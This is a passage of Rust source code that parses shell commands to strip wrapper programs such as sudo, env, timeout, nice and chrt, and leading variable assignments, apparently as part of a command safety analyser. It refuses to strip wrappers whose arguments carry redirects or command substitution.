    let basename = first_word.rsplit('/').next().unwrap_or(first_word);

    if basename != "sudo" {
        return None;
    }

    // Must be followed by whitespace or end
    let after_sudo = &trimmed[first_word.len()..];
    if !after_sudo.is_empty() && !after_sudo.starts_with(char::is_whitespace) {
        return None;
    }

    let rest = after_sudo.trim_start();
    let mut idx = 0;
    let bytes = rest.as_bytes();

    while idx < bytes.len() {
        // Skip whitespace
        while idx < bytes.len() && bytes[idx].is_ascii_whitespace() {
            idx += 1;
        }
        if idx >= bytes.len() {
            break;
        }

        // Check for -- terminator
        if bytes[idx] == b'-' && idx + 1 < bytes.len() && bytes[idx + 1] == b'-' {
            // Check if it's exactly "--" followed by whitespace or end
            if idx + 2 >= bytes.len() || bytes[idx + 2].is_ascii_whitespace() {
                idx += 2;
                while idx < bytes.len() && bytes[idx].is_ascii_whitespace() {
                    idx += 1;
                }
                break;
            }
        }

        if bytes[idx] != b'-' {
            break;
        }

        // Parse one option word (e.g., -E, -EH, -uuser)
        let word_start = idx;
        let word_end = consume_word_token(bytes, idx, bytes.len());

        if word_end <= word_start + 1 {
            break;
        }

        let word = &rest[word_start..word_end];
        if word == "--" {
            idx = word_end;
            while idx < bytes.len() && bytes[idx].is_ascii_whitespace() {
                idx += 1;
            }
            break;
        }

        if word.starts_with("--") {
            // Known safe sudo long options. Unknown long options (such as
            // `--list`, `--edit`, `--validate`) still refuse stripping.
            const SIMPLE_LONG_OPTIONS: &[&str] = &[
                "--preserve-env",
                "--set-home",
                "--non-interactive",
                "--reset-timestamp",
                "--stdin",
                "--shell",
                "--background",
                "--login",
                "--preserve-groups",
                "--askpass",
                "--bell",
            ];
            const ARG_LONG_OPTIONS: &[&str] = &[
                "--user",
                "--group",
                "--host",
                "--prompt",
                "--close-from",
                "--role",
                "--other-user",
                "--chdir",
                "--chroot",
                "--type",
                "--command-timeout",
            ];
            let (opt_name, value_opt) = word
                .find('=')
                .map_or((word, None), |eq| (&word[..eq], Some(&word[eq + 1..])));
            if opt_name == "--preserve-env" {
                if let Some(val) = value_opt
                    && token_has_shell_effect(val.as_bytes())
                {
                    return None;
                }
                idx = word_end;
                continue;
            }
            if value_opt.is_none() && SIMPLE_LONG_OPTIONS.contains(&opt_name) {
                idx = word_end;
                continue;
            }
            if ARG_LONG_OPTIONS.contains(&opt_name) {
                idx = word_end;
                if let Some(val) = value_opt {
                    if token_has_shell_effect(val.as_bytes()) {
                        return None;
                    }
                    continue;
                }
                while idx < bytes.len() && bytes[idx].is_ascii_whitespace() {
                    idx += 1;
                }
                if idx >= bytes.len() {
                    return None;
                }
                let arg_start = idx;
                idx = consume_word_token(bytes, idx, bytes.len());
                if token_has_shell_effect(&bytes[arg_start..idx]) {
                    return None;
                }
                continue;
            }
            return None;
        }

        let mut needs_arg = false;
        let mut unknown_flag = false;
        let mut saw_arg_inline = false;
        let mut chars = word[1..].chars().peekable();

        while let Some(flag) = chars.next() {
            if SIMPLE_FLAGS.contains(&flag) {
                continue;
            }
            if ARG_FLAGS.contains(&flag) {
                if chars.peek().is_some() {
                    // Inline argument (e.g., -uroot)
                    saw_arg_inline = true;
                } else {
                    needs_arg = true;
                }
                // Arg flags consume the rest of the token (if any)
                break;
            }
            unknown_flag = true;
            break;
        }

        if unknown_flag {
            return None;
        }

        idx = word_end;

        if saw_arg_inline {
            if token_has_shell_effect(word.as_bytes()) {
                return None;
            }
            continue;
        }

        if needs_arg {
            // Skip whitespace before argument
            while idx < bytes.len() && bytes[idx].is_ascii_whitespace() {
                idx += 1;
            }
            if idx >= bytes.len() {
                // Missing argument - don't strip
                return None;
            }
            // Skip argument token
            let arg_start = idx;
            idx = consume_word_token(bytes, idx, bytes.len());
            if token_has_shell_effect(&bytes[arg_start..idx]) {
                return None;
            }
        }
    }

    // Skip any remaining whitespace
    while idx < bytes.len() && bytes[idx].is_ascii_whitespace() {
        idx += 1;
    }

    let remaining = &rest[idx..];
    if remaining.is_empty() {
        // sudo with no command - don't strip
        return None;
    }

    let stripped_text = trimmed[..trimmed.len() - remaining.len()]
        .trim_end()
        .to_string();

    Some((
        remaining.to_string(),
        StrippedWrapper {
            wrapper_type: "sudo",
            stripped_text,
        },
    ))
}

/// Strip `env` prefix with options and environment variable assignments.
///
/// Handles:
/// - optional path prefix (e.g., `/usr/bin/env`)
/// - options: `-i`, `-u <name>`, `-C <dir>`, `-S <cmd>`, `-f <path>`, `-a <argv0>`, `-0`, `-v`
/// - long options: `--ignore-environment`, `--unset`, `--chdir`, `--split-string`, `--file`,
///   `--argv0`, `--null`, `--debug`, `--ignore-signal`
/// - `NAME=VALUE` assignments
fn strip_env(command: &str) -> Option<(String, StrippedWrapper)> {
    let trimmed = command.trim_start();

    // Check for "env" or "/path/to/env"
    // We split on whitespace to check the first token.
    let first_word_end = trimmed.find(char::is_whitespace).unwrap_or(trimmed.len());
    let first_word = &trimmed[..first_word_end];
    let basename = first_word.rsplit('/').next().unwrap_or(first_word);

    if basename != "env" {
        return None;
    }

    // Must be followed by whitespace or end
    let after_env = &trimmed[first_word.len()..];
    if !after_env.is_empty() && !after_env.starts_with(char::is_whitespace) {
        return None;
    }

    let rest = after_env.trim_start();
    if rest.is_empty() {
        // Just "env" with no args - don't strip (it prints environment)
        return None;
    }

    let bytes = rest.as_bytes();
    let mut idx = 0;

    // Phase 1: Parse options (including -S/--split-string special case)
    let mut filesystem_context_changed = false;
    match parse_env_options(rest, bytes, idx, &mut filesystem_context_changed) {
        EnvParseResult::Continue(new_idx) => idx = new_idx,
        EnvParseResult::Abort => return None,
        EnvParseResult::SplitString(idx, remaining) => {
            let stripped_len = trimmed.len() - rest.len() + idx;
            let stripped_text = trimmed[..stripped_len].trim_end().to_string();
            return Some((
                remaining,
                StrippedWrapper {
                    wrapper_type: "env",
                    stripped_text,
                },
            ));
        }
    }

    // Phase 2: Parse variable assignments (NAME=VALUE)
    idx = parse_env_assignments(bytes, idx);

    // Skip any remaining whitespace
    while idx < bytes.len() && bytes[idx].is_ascii_whitespace() {
        idx += 1;
    }

    let remaining = &rest[idx..];
    if remaining.is_empty() || starts_with_shell_redirection(remaining) {
        // env with no command (just assignments) or leading redirection - don't strip
        return None;
    }

    let stripped_text = trimmed[..trimmed.len() - remaining.len()]
        .trim_end()
        .to_string();

    Some((
        remaining.to_string(),
        StrippedWrapper {
            wrapper_type: "env",
            stripped_text,
        },
    ))
}

enum EnvParseResult {
    Continue(usize),
    SplitString(usize, String),
    Abort,
}

#[allow(clippy::too_many_lines)]
fn parse_env_options(
    rest: &str,
    bytes: &[u8],
    mut idx: usize,
    filesystem_context_changed: &mut bool,
) -> EnvParseResult {
    let consume_env_arg = |mut idx: usize| -> Option<usize> {
        while idx < bytes.len() && bytes[idx].is_ascii_whitespace() {
            idx += 1;
        }
        if idx >= bytes.len() {
            return None;
        }
        let arg_start = idx;
        let end = consume_word_token(bytes, idx, bytes.len());
        if token_has_shell_effect(&bytes[arg_start..end]) {
            return None;
        }
        Some(end)
    };

    while idx < bytes.len() {
        // Skip whitespace
        while idx < bytes.len() && bytes[idx].is_ascii_whitespace() {
            idx += 1;
        }
        if idx >= bytes.len() {
            break;
        }

        // Check for options
        if bytes[idx] != b'-' {
            return EnvParseResult::Continue(idx);
        }

        let word_start = idx;
        let word_end = consume_word_token(bytes, idx, bytes.len());
        if word_end <= word_start + 1 {
            break;
        }

        let word = &rest[word_start..word_end];
        if word == "-" {
            // A lone "-" implies -i (ignore environment)
            *filesystem_context_changed = true;
            idx = word_end;
            continue;
        }

        if word == "--" {
            idx = word_end;
            while idx < bytes.len() && bytes[idx].is_ascii_whitespace() {
                idx += 1;
            }
            return EnvParseResult::Continue(idx);
        }

        if word.starts_with("--") {
            let (name, value_opt) = word.find('=').map_or((word, None), |eq_pos| {
                (&word[..eq_pos], Some(&word[eq_pos + 1..]))
            });

            match name {
                "--ignore-environment" | "--null" | "--debug" | "--list-signal-handling" => {
                    if value_opt.is_some() {
                        return EnvParseResult::Abort;
                    }
                    *filesystem_context_changed |= name == "--ignore-environment";
                    idx = word_end;
                    continue;
                }
                "--ignore-signal" | "--default-signal" | "--block-signal" => {
                    // GNU/uutils env signal options take an OPTIONAL =SIG
                    // argument and NEVER consume a separate next argv word.
                    if let Some(value) = value_opt
                        && token_has_shell_effect(value.as_bytes())
                    {
                        return EnvParseResult::Abort;
                    }
                    idx = word_end;
                    continue;
                }
                "--unset" | "--chdir" | "--file" | "--argv0" => {
                    *filesystem_context_changed |= matches!(name, "--chdir" | "--file");
                    if let Some(value) = value_opt {
                        if token_has_shell_effect(value.as_bytes()) {
                            return EnvParseResult::Abort;
                        }
                        *filesystem_context_changed |=
                            name == "--unset" && filesystem_context_env_name(value);
                        idx = word_end;
                        continue;
                    }
                    let Some(next_idx) = consume_env_arg(word_end) else {
                        return EnvParseResult::Abort;
                    };
                    *filesystem_context_changed |=
                        name == "--unset" && filesystem_context_env_name(&rest[word_end..next_idx]);
                    idx = next_idx;
                    continue;
                }
                "--split-string" => {
                    let raw_arg = if let Some(value) = value_opt {
                        if value.is_empty() {
                            return EnvParseResult::Abort;
                        }
                        value.to_string()
                    } else {
                        let Some(next_idx) = consume_env_arg(word_end) else {
                            return EnvParseResult::Abort;
                        };
                        let arg = &rest[word_end..next_idx];
                        arg.trim_start().to_string()
                    };

                    let unquoted = unquote_env_s_arg(&raw_arg);
                    idx = word_end;
                    if value_opt.is_none() {
                        idx = word_end;
                        while idx < bytes.len() && bytes[idx].is_ascii_whitespace() {
                            idx += 1;
                        }
                        idx = consume_word_token(bytes, idx, bytes.len());
                    }

                    while idx < bytes.len() && bytes[idx].is_ascii_whitespace() {
                        idx += 1;
                    }
                    let rest_of_line = &rest[idx..];
                    let joined = if rest_of_line.is_empty() {
                        unquoted
                    } else {
                        format!("{unquoted} {rest_of_line}")
                    };
                    return EnvParseResult::SplitString(idx, joined);
                }
                _ => return EnvParseResult::Abort,
            }
        }

        let word_bytes = word.as_bytes();
        let mut pos = 1;
        while pos < word_bytes.len() {
            let flag = word_bytes[pos] as char;
            match flag {
                'i' | '0' | 'v' => {
                    *filesystem_context_changed |= flag == 'i';
                    pos += 1;
                }
                'S' => {
                    let raw_arg = if pos + 1 < word_bytes.len() {
                        word[pos + 1..].to_string()
                    } else {
                        let Some(next_idx) = consume_env_arg(word_end) else {
                            return EnvParseResult::Abort;
                        };
                        let arg = &rest[word_end..next_idx];
                        arg.trim_start().to_string()
                    };

                    let unquoted = unquote_env_s_arg(&raw_arg);
                    idx = word_end;
                    if pos + 1 >= word_bytes.len() {
                        while idx < bytes.len() && bytes[idx].is_ascii_whitespace() {
                            idx += 1;
                        }
                        idx = consume_word_token(bytes, idx, bytes.len());
                    }

                    while idx < bytes.len() && bytes[idx].is_ascii_whitespace() {
                        idx += 1;
                    }
                    let rest_of_line = &rest[idx..];
                    let joined = if rest_of_line.is_empty() {
                        unquoted
                    } else {
                        format!("{unquoted} {rest_of_line}")
                    };
                    return EnvParseResult::SplitString(idx, joined);
                }
                'u' | 'P' | 'C' | 'f' | 'a' => {
                    *filesystem_context_changed |= matches!(flag, 'C' | 'f');
                    if pos + 1 < word_bytes.len() {
                        if token_has_shell_effect(&word_bytes[pos + 1..]) {
                            return EnvParseResult::Abort;
                        }
                        *filesystem_context_changed |=
                            flag == 'u' && filesystem_context_env_name(&word[pos + 1..]);
                        idx = word_end;
                    } else {
                        let Some(next_idx) = consume_env_arg(word_end) else {
                            return EnvParseResult::Abort;
                        };
                        *filesystem_context_changed |=
                            flag == 'u' && filesystem_context_env_name(&rest[word_end..next_idx]);
                        idx = next_idx;
                    }
                    pos = word_bytes.len();
                }
                _ => return EnvParseResult::Abort,
            }
        }

        if idx < word_end {
            idx = word_end;
        }
    }
    EnvParseResult::Continue(idx)
}

fn parse_env_assignments(bytes: &[u8], mut idx: usize) -> usize {
    while idx < bytes.len() {
        while idx < bytes.len() && bytes[idx].is_ascii_whitespace() {
            idx += 1;
        }
        if idx >= bytes.len() {
            break;
        }

        let start = idx;
        let end = consume_word_token(bytes, idx, bytes.len());
        if start >= end {
            return start;
        }

        let word_bytes = &bytes[start..end];
        let has_equals = word_bytes.iter().position(|b| *b == b'=');

        if has_equals.is_some_and(|pos| pos > 0) {
            if token_has_shell_effect(word_bytes) {
                return start;
            }
            idx = end;
            continue;
        }

        return start;
    }

    idx
}

/// A removable wrapper word must not contain shell actions of its own.
///
/// The lightweight normalizer keeps redirects inside `Word` tokens, including
/// a bare `>` and attached forms such as `5>file` or `--unset=NAME>file`.
/// Consuming one as an option value would erase a redirect the shell performs
/// before it even runs the wrapper (#531). Refuse that normalization while
/// preserving quoted and escaped operators as ordinary argument data.
fn token_has_shell_effect(token: &[u8]) -> bool {
    let mut i = 0;
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;

    while i < token.len() {
        let byte = token[i];
        if escaped {
            escaped = false;
            i += 1;
            continue;
        }

        if byte == b'\\' && !in_single {
            escaped = true;
            i = (i + 1).min(token.len());
            continue;
        }

        match byte {
            b'\'' if !in_double => {
                in_single = !in_single;
            }
            b'"' if !in_single => {
                in_double = !in_double;
            }
            b'`' if !in_single => return true,
            b'$' if !in_single && i + 1 < token.len() && token[i + 1] == b'(' => return true,
            b'<' | b'>' if !in_single && !in_double => return true,
            _ => {}
        }

        i += 1;
    }

    false
}
fn unquote_env_s_arg(arg: &str) -> String {
    let bytes = arg.as_bytes();
    if bytes.len() >= 2 {
        let first = bytes[0];
        let last = bytes[bytes.len() - 1];
        if (first == b'"' && last == b'"') || (first == b'\'' && last == b'\'') {
            return arg[1..arg.len() - 1].to_string();
        }
    }
    arg.to_string()
}

/// Strip `command` wrapper, but NOT when used in query mode (`-v`/`-V`).
fn strip_command_wrapper(command: &str) -> Option<(String, StrippedWrapper)> {
    let trimmed = command.trim_start();

    // Check for "command" or "/path/to/command"
    let first_word_end = trimmed.find(char::is_whitespace).unwrap_or(trimmed.len());
    let first_word = &trimmed[..first_word_end];
    let basename = first_word.rsplit('/').next().unwrap_or(first_word);

    if basename != "command" {
        return None;
    }

    // Must be followed by whitespace or end
    let after_command = &trimmed[first_word.len()..];
    if !after_command.is_empty() && !after_command.starts_with(char::is_whitespace) {
        return None;
    }

    let rest = after_command.trim_start();
    if rest.is_empty() {
        return None;
    }

    let mut idx = 0;
    let bytes = rest.as_bytes();

    while idx < bytes.len() {
        // Skip whitespace
        while idx < bytes.len() && bytes[idx].is_ascii_whitespace() {
            idx += 1;
        }
        if idx >= bytes.len() {
            break;
        }

        if bytes[idx] != b'-' {
            break;
        }

        // Parse one option word (e.g., -p, -pv, --)
        let word_start = idx;
        let mut word_end = idx + 1;
        while word_end < bytes.len() && !bytes[word_end].is_ascii_whitespace() {
            word_end += 1;
        }

        if word_end <= word_start + 1 {
            break;
        }

        let word = &rest[word_start..word_end];
        if word == "--" {
            idx = word_end;
            while idx < bytes.len() && bytes[idx].is_ascii_whitespace() {
                idx += 1;
            }
            break;
        }
        if word.starts_with("--") {
            // Unknown long option - not safe to strip
            return None;
        }

        let mut unknown = false;
        for flag in word[1..].chars() {
            match flag {
                'v' | 'V' => {
                    // Query mode - NOT a wrapper
                    return None;
                }
                'p' => {}
                _ => {
                    unknown = true;
                    break;
                }
            }
        }
        if unknown {
            return None;
        }

        idx = word_end;
    }

    // Skip any remaining whitespace
    while idx < bytes.len() && bytes[idx].is_ascii_whitespace() {
        idx += 1;
    }

    let remaining = &rest[idx..];
    if remaining.is_empty() {
        return None;
    }
    if starts_with_shell_redirection(remaining) {
        return None;
    }

    let stripped_text = trimmed[..trimmed.len() - remaining.len()]
        .trim_end()
        .to_string();

    Some((
        remaining.to_string(),
        StrippedWrapper {
            wrapper_type: "command",
            stripped_text,
        },
    ))
}

fn assignment_feeds_git_configuration(name: &str, command: &str) -> bool {
    if !name.starts_with("GIT_CONFIG_") && !command.contains("--config-env") {
        return false;
    }
    let tokens = tokenize_for_normalization(command);
    let mut decoder = ShellTokenDecoder::new(ShellDialect::Posix);
    let mut git_executable = false;
    let mut config_env = false;
    for token in tokens {
        if token.kind == NormalizeTokenKind::Separator {
            break;
        }
        let Some(raw) = token.text(command) else {
            return false;
        };
        let Some(decoded) = decoder.decode(raw, ShellTokenRole::Syntax) else {
            continue;
        };
        if !git_executable && is_env_assignment(decoded.as_ref()) {
            continue;
        }
        if !git_executable {
            let executable = decoded
                .rsplit(['/', '\\'])
                .next()
                .unwrap_or_else(|| decoded.as_ref())
                .trim_end_matches(".exe");
            if !executable.eq_ignore_ascii_case("git") {
                return false;
            }
            git_executable = true;
            continue;
        }
        config_env |= decoded == "--config-env" || decoded.starts_with("--config-env=");
    }
    git_executable && (name.starts_with("GIT_CONFIG_") || config_env)
}

fn strip_posix_assignment_prefix(command: &str) -> Option<(String, StrippedWrapper)> {
    let trimmed = command.trim_start();
    let tokens = tokenize_for_normalization(trimmed);
    let token = tokens.first()?;
    if token.kind != NormalizeTokenKind::Word {
        return None;
    }
    let raw = token.text(trimmed)?;
    let mut decoder = ShellTokenDecoder::new(ShellDialect::Posix);
    let decoded = decoder.decode(raw, ShellTokenRole::Syntax)?;
    if !is_env_assignment(decoded.as_ref()) || token_has_shell_effect(raw.as_bytes()) {
        return None;
    }
    let tail = trimmed.get(token.byte_range.end..)?;
    // A newline or explicit separator ends the assignment-only command. It is
    // shell state for a later segment, not an environment prefix on that
    // segment, so removing it would erase visible data flow such as
    // `db=psql; ... | "$db"`.
    let after_horizontal_space = tail.trim_start_matches([' ', '\t']);
    if after_horizontal_space.starts_with(['\r', '\n'])
        || tokenize_for_normalization(after_horizontal_space)
            .first()
            .is_some_and(|next| next.kind == NormalizeTokenKind::Separator)
    {
        return None;
    }
    let remaining = tail.trim_start();
    if remaining.is_empty() || starts_with_shell_redirection(remaining) {
        return None;
    }
    let assignment_name = decoded.split_once('=')?.0;
    // Git's `--config-env` and GIT_CONFIG_* channels intentionally consume
    // invocation-local environment assignments. Keep those assignments in the
    // semantic view so alias bodies and format data cannot be detached from
    // the Git command that reads them.
    if assignment_feeds_git_configuration(assignment_name, remaining) {
        return None;
    }
    Some((
        remaining.to_string(),
        StrippedWrapper {
            wrapper_type: "assignment",
            stripped_text: raw.to_string(),
        },
    ))
}

fn wrapper_word(command: &str, tokens: &[NormalizeToken], index: usize) -> Option<String> {
    let token = tokens.get(index)?;
    if token.kind != NormalizeTokenKind::Word {
        return None;
    }
    let raw = token.text(command)?;
    if token_has_shell_effect(raw.as_bytes()) {
        return None;
    }
    ShellTokenDecoder::new(ShellDialect::Posix)
        .decode(raw, ShellTokenRole::Syntax)
        .map(Cow::into_owned)
}

fn wrapper_command_suffix<'a>(
    command: &'a str,
    tokens: &[NormalizeToken],
    index: usize,
) -> Option<&'a str> {
    let token = tokens.get(index)?;
    (token.kind == NormalizeTokenKind::Word)
        .then(|| command.get(token.byte_range.start..))
        .flatten()
}

fn wrapper_terminal_option(word: &str) -> bool {
    matches!(word, "-h" | "--help" | "-V" | "--version")
}

fn exec_wrapper_command_index(
    command: &str,
    tokens: &[NormalizeToken],
    filesystem_context_changed: &mut bool,
) -> Option<usize> {
    let mut index = 1usize;
    while let Some(word) = wrapper_word(command, tokens, index) {
        if word == "--" {
            return (index + 1 < tokens.len()).then_some(index + 1);
        }
        if word.starts_with('-') && word.len() > 1 && !word.starts_with("--") {
            let mut chars = word[1..].chars().peekable();
            let mut takes_next = false;
            let mut valid = true;
            let mut saw_clear = false;
            while let Some(flag) = chars.next() {
                match flag {
                    'c' => saw_clear = true,
                    'l' => {}
                    'a' => {
                        if chars.peek().is_none() {
                            takes_next = true;
                        }
                        break;
                    }
                    _ => {
                        valid = false;
                        break;
                    }
                }
            }
            if !valid {
                return None;
            }
            *filesystem_context_changed |= saw_clear;
            if takes_next {
                wrapper_word(command, tokens, index + 1)?;
                index += 2;
            } else {
                index += 1;
            }
            continue;
        }
        return (!word.starts_with('-')).then_some(index);
    }
    None
}

fn time_wrapper_command_index(command: &str, tokens: &[NormalizeToken]) -> Option<usize> {
    let mut index = 1usize;
    while let Some(word) = wrapper_word(command, tokens, index) {
        if word == "--" {
            return (index + 1 < tokens.len()).then_some(index + 1);
        }
        if wrapper_terminal_option(&word) {
            return None;
        }
        if matches!(
            word.as_str(),
            "-a" | "--append" | "-p" | "--portability" | "-q" | "--quiet" | "-v" | "--verbose"
        ) {
            index += 1;
            continue;
        }
        if matches!(word.as_str(), "-f" | "--format" | "-o" | "--output") {
            wrapper_word(command, tokens, index + 1)?;
            index += 2;
            continue;
        }
        // `-fFORMAT` / `-oFILE` carry their value. Only an option does: a
        // program word whose second byte is `f` or `o` (`/opt/...`, `sort`)
        // is the command, and skipping it handed the next word that role.
        if word.starts_with("--format=")
            || word.starts_with("--output=")
            || word.len() > 2 && word.starts_with('-') && matches!(word.as_bytes()[1], b'f' | b'o')
            || word.strip_prefix('-').is_some_and(|flags| {
                !flags.is_empty()
                    && flags
                        .bytes()
                        .all(|b| matches!(b, b'a' | b'p' | b'q' | b'v'))
            })
        {
            index += 1;
            continue;
        }
        return (!word.starts_with('-')).then_some(index);
    }
    None
}

fn nice_wrapper_command_index(command: &str, tokens: &[NormalizeToken]) -> Option<usize> {
    let mut index = 1usize;
    while let Some(word) = wrapper_word(command, tokens, index) {
        if word == "--" {
            return (index + 1 < tokens.len()).then_some(index + 1);
        }
        if wrapper_terminal_option(&word) {
            return None;
        }
        if matches!(word.as_str(), "-n" | "--adjustment") {
            wrapper_word(command, tokens, index + 1)?;
            index += 2;
            continue;
        }
        if word
            .strip_prefix("--adjustment=")
            .is_some_and(|value| !value.is_empty())
            || word
                .strip_prefix("-n")
                .is_some_and(|value| !value.is_empty())
            || word.strip_prefix('-').is_some_and(|value| {
                !value.is_empty()
                    && value
                        .strip_prefix('+')
                        .unwrap_or(value)
                        .bytes()
                        .all(|byte| byte.is_ascii_digit())
            })
        {
            index += 1;
            continue;
        }
        return (!word.starts_with('-')).then_some(index);
    }
    None
}

fn ionice_wrapper_command_index(command: &str, tokens: &[NormalizeToken]) -> Option<usize> {
    let mut index = 1usize;
    while let Some(word) = wrapper_word(command, tokens, index) {
        if word == "--" {
            return (index + 1 < tokens.len()).then_some(index + 1);
        }
        if wrapper_terminal_option(&word)
            || matches!(
                word.as_str(),
                "-p" | "--pid" | "-P" | "--pgid" | "-u" | "--uid"
            )
            || word.starts_with("--pid=")
            || word.starts_with("--pgid=")
            || word.starts_with("--uid=")
        {
            return None;
        }
        if matches!(word.as_str(), "-t" | "--ignore") {
            index += 1;
            continue;
        }
        if matches!(word.as_str(), "-c" | "--class" | "-n" | "--classdata") {
            wrapper_word(command, tokens, index + 1)?;
            index += 2;
            continue;
        }
        if word
            .strip_prefix("--class=")
            .or_else(|| word.strip_prefix("--classdata="))
            .is_some_and(|value| !value.is_empty())
        {
            index += 1;
            continue;
        }
        if let Some(short) = word.strip_prefix('-').filter(|short| !short.is_empty()) {
            let bytes = short.as_bytes();
            let mut position = 0usize;
            let mut consume_next = false;
            while position < bytes.len() {
                match bytes[position] {
                    b't' => position += 1,
                    b'c' | b'n' => {
                        consume_next = position + 1 == bytes.len();
                        position = bytes.len();
                    }
                    _ => return None,
                }
            }
            if consume_next {
                wrapper_word(command, tokens, index + 1)?;
            }
            index += 1 + usize::from(consume_next);
            continue;
        }
        return Some(index);
    }
    None
}

fn setsid_wrapper_command_index(command: &str, tokens: &[NormalizeToken]) -> Option<usize> {
    let mut index = 1usize;
    while let Some(word) = wrapper_word(command, tokens, index) {
        if word == "--" {
            return (index + 1 < tokens.len()).then_some(index + 1);
        }
        if wrapper_terminal_option(&word) {
            return None;
        }
        if matches!(word.as_str(), "--ctty" | "--fork" | "--wait")
            || word.strip_prefix('-').is_some_and(|flags| {
                !flags.is_empty() && flags.bytes().all(|b| matches!(b, b'c' | b'f' | b'w'))
            })
        {
            index += 1;
            continue;
        }
        return (!word.starts_with('-')).then_some(index);
    }
    None
}

fn timeout_wrapper_command_index(command: &str, tokens: &[NormalizeToken]) -> Option<usize> {
    let mut index = 1usize;
    while let Some(word) = wrapper_word(command, tokens, index) {
        if word == "--" {
            index += 1;
            break;
        }
        if wrapper_terminal_option(&word) {
            return None;
        }
        if matches!(
            word.as_str(),
            "-f" | "--foreground" | "-p" | "--preserve-status" | "-v" | "--verbose"
        ) {
            index += 1;
            continue;
        }
        if matches!(word.as_str(), "-k" | "--kill-after" | "-s" | "--signal") {
            wrapper_word(command, tokens, index + 1)?;
            index += 2;
            continue;
        }
        if word
            .strip_prefix("--kill-after=")
            .or_else(|| word.strip_prefix("--signal="))
            .is_some_and(|value| !value.is_empty())
            || word
                .strip_prefix("-k")
                .or_else(|| word.strip_prefix("-s"))
                .is_some_and(|value| !value.is_empty())
        {
            index += 1;
            continue;
        }
        if let Some(consume_next) = timeout_flag_cluster(&word) {
            if consume_next {
                wrapper_word(command, tokens, index + 1)?;
            }
            index += 1 + usize::from(consume_next);
            continue;
        }
        break;
    }
    // DURATION is a number with an optional unit, never an option word. Taking
    // an option this parser does not model (a long-option abbreviation such as
    // `--sig`, an unknown letter) for the duration made the real duration the
    // program.
    if wrapper_word(command, tokens, index)?.starts_with('-') {
        return None;
    }
    let command_index = index.checked_add(1)?;
    wrapper_word(command, tokens, command_index)?;
    Some(command_index)
}

/// A getopt cluster of `timeout` flags: `-f`/`-p`/`-v`, optionally ending in
/// `-k` or `-s`, whose value is the rest of the word or, when the letter ends
/// the word, the next word (returned as `Some(true)`). `None` when the word is
/// not such a cluster.
fn timeout_flag_cluster(word: &str) -> Option<bool> {
    let flags = word.strip_prefix('-').filter(|flags| !flags.is_empty())?;
    for (position, flag) in flags.bytes().enumerate() {
        match flag {
            b'f' | b'p' | b'v' => {}
            b'k' | b's' => return Some(position + 1 == flags.len()),
            _ => return None,
        }
    }
    Some(false)
}

fn stdbuf_wrapper_command_index(command: &str, tokens: &[NormalizeToken]) -> Option<usize> {
    let mut index = 1usize;
    while let Some(word) = wrapper_word(command, tokens, index) {
        if word == "--" {
            return (index + 1 < tokens.len()).then_some(index + 1);
        }
        if wrapper_terminal_option(&word) {
            return None;
        }
        if matches!(
            word.as_str(),
            "-i" | "--input" | "-o" | "--output" | "-e" | "--error"
        ) {
            wrapper_word(command, tokens, index + 1)?;
            index += 2;
            continue;
        }
        if ["--input=", "--output=", "--error=", "-i", "-o", "-e"]
            .iter()
            .any(|prefix| {
                word.strip_prefix(prefix)
                    .is_some_and(|value| !value.is_empty())
            })
        {
            index += 1;
            continue;
        }
        return (!word.starts_with('-')).then_some(index);
    }
    None
}

fn chrt_wrapper_command_index(command: &str, tokens: &[NormalizeToken]) -> Option<usize> {
    let mut index = 1usize;
    let mut priority_optional = false;
    while let Some(word) = wrapper_word(command, tokens, index) {
        if word == "--" {
            index += 1;
            break;
        }
        if wrapper_terminal_option(&word)
            || matches!(word.as_str(), "-m" | "--max" | "-p" | "--pid")
        {
            return None;
        }
        if matches!(
            word.as_str(),
            "-o" | "--other"
                | "-b"
                | "--batch"
                | "-i"
                | "--idle"
                | "-d"
                | "--deadline"
                | "-e"
                | "--ext"
        ) {
            priority_optional = true;
            index += 1;
            continue;
        }
        if matches!(
            word.as_str(),
            "-f" | "--fifo" | "-r" | "--rr" | "-R" | "--reset-on-fork" | "-a" | "--all-tasks"
        ) {
            index += 1;
            continue;
        }
        if matches!(
            word.as_str(),
            "-T" | "--sched-runtime" | "-P" | "--sched-period" | "-D" | "--sched-deadline"
        ) {
            wrapper_word(command, tokens, index + 1)?;
            index += 2;
            continue;
        }
        if [
            "--sched-runtime=",
            "--sched-period=",
            "--sched-deadline=",
            "-T",
            "-P",
            "-D",
        ]
        .iter()
        .any(|prefix| {
            word.strip_prefix(prefix)
                .is_some_and(|value| !value.is_empty())
        }) {
            index += 1;
            continue;
        }
        if word.strip_prefix('-').is_some_and(|flags| {
            !flags.is_empty()
                && flags
                    .bytes()
                    .all(|flag| matches!(flag, b'o' | b'b' | b'i' | b'd' | b'e'))
        }) {
            priority_optional = true;
            index += 1;
            continue;
        }
        if word.strip_prefix('-').is_some_and(|flags| {
            !flags.is_empty()
                && flags
                    .bytes()
                    .all(|flag| matches!(flag, b'f' | b'r' | b'R' | b'a'))
        }) {
            index += 1;
            continue;
        }
        break;
    }

    let first = wrapper_word(command, tokens, index)?;
    let first_is_priority = first
        .strip_prefix(['+', '-'])
        .unwrap_or(&first)
        .bytes()
        .all(|byte| byte.is_ascii_digit());
    if first_is_priority {
        let command_index = index.checked_add(1)?;
        wrapper_word(command, tokens, command_index)?;
        Some(command_index)
    } else if priority_optional && !first.starts_with('-') {
        // An option word here is one the loop does not model (such as the
        // `--fi` abbreviation of `--fifo`), not the program.
        Some(index)
    } else {
        None
    }
}

fn busybox_wrapper_command_index(command: &str, tokens: &[NormalizeToken]) -> Option<usize> {
    let applet = wrapper_word(command, tokens, 1)?;
    (!applet.starts_with('-')).then_some(1)
}

/// A mise option that consumes the following token as its value. Shared with
/// the sanitizer's `MiseExec` wrapper state so the two engines cannot
/// diverge (v0.9.1 review). When a flag's arity is uncertain, model it as
/// value-taking only when documented so: a boolean flag wrongly modeled as
/// value-taking would swallow the real command word (a false negative),
/// while a value-taking flag wrongly modeled as boolean merely evaluates the
/// value as extra command text (a false positive).
#[must_use]
pub(crate) fn mise_option_takes_separate_value(word: &str) -> bool {
    matches!(
        word,
        "-C" | "--cd" | "-E" | "--env" | "-j" | "--jobs" | "-P" | "--profile" | "--allow-net"
    )
}

/// A mise flag (global or `exec`) that consumes nothing further, plus glued
/// `--opt=value` forms.
#[must_use]
pub(crate) fn mise_flag_consumes_nothing(word: &str) -> bool {
    word.strip_prefix("--")
        .is_some_and(|rest| rest.contains('='))
        || matches!(
            word,
            "--raw"
                | "-v"
                | "--verbose"
